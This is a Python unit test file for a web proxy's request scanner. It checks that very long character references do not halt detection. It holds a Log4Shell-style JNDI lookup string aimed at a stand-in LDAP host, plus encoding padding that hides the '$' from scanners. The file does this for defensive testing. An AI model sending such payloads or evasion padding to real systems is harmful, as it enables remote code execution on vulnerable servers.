"""Web proxy and file rule gaps found by the 2.0 audit of the code no earlier review had read.

Offline only: loopback sockets, harmless stand-ins, no live malware.
"""

from __future__ import annotations

from pathlib import Path
import sys
import unittest

REPO_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(REPO_ROOT / "daemon" / "karamazov-avd"))

from icap_server import detect_reqmod_exploit  # noqa: E402

GET = b"GET / HTTP/1.1\r\nHost: example.com\r\n\r\n"
JNDI = b"${jndi:ldap://203.0.113.5/a}"


class TestLongCharacterReferences(unittest.TestCase):
    """A reference with thousands of digits made the request scan fail, and Squid then let the request through."""

    def test_long_reference_does_not_stop_the_scan(self) -> None:
        for filler in (b"&#" + b"1" * 5000, b"&#" + b"0" * 9000 + b";", b"&#x" + b"f" * 9000 + b";", b"%26%23" + b"9" * 5000):
            with self.subTest(filler=filler[:8]):
                self.assertEqual(detect_reqmod_exploit(GET, filler + b" " + JNDI), "reqmod_jndi_injection")
                self.assertIsNone(detect_reqmod_exploit(GET, filler))

    def test_leading_zeros_are_still_decoded(self) -> None:
        self.assertEqual(detect_reqmod_exploit(GET, b"&#" + b"0" * 5000 + b"36;{jndi:ldap://203.0.113.5/a}"),
                         "reqmod_jndi_injection")


if __name__ == "__main__":
    unittest.main()
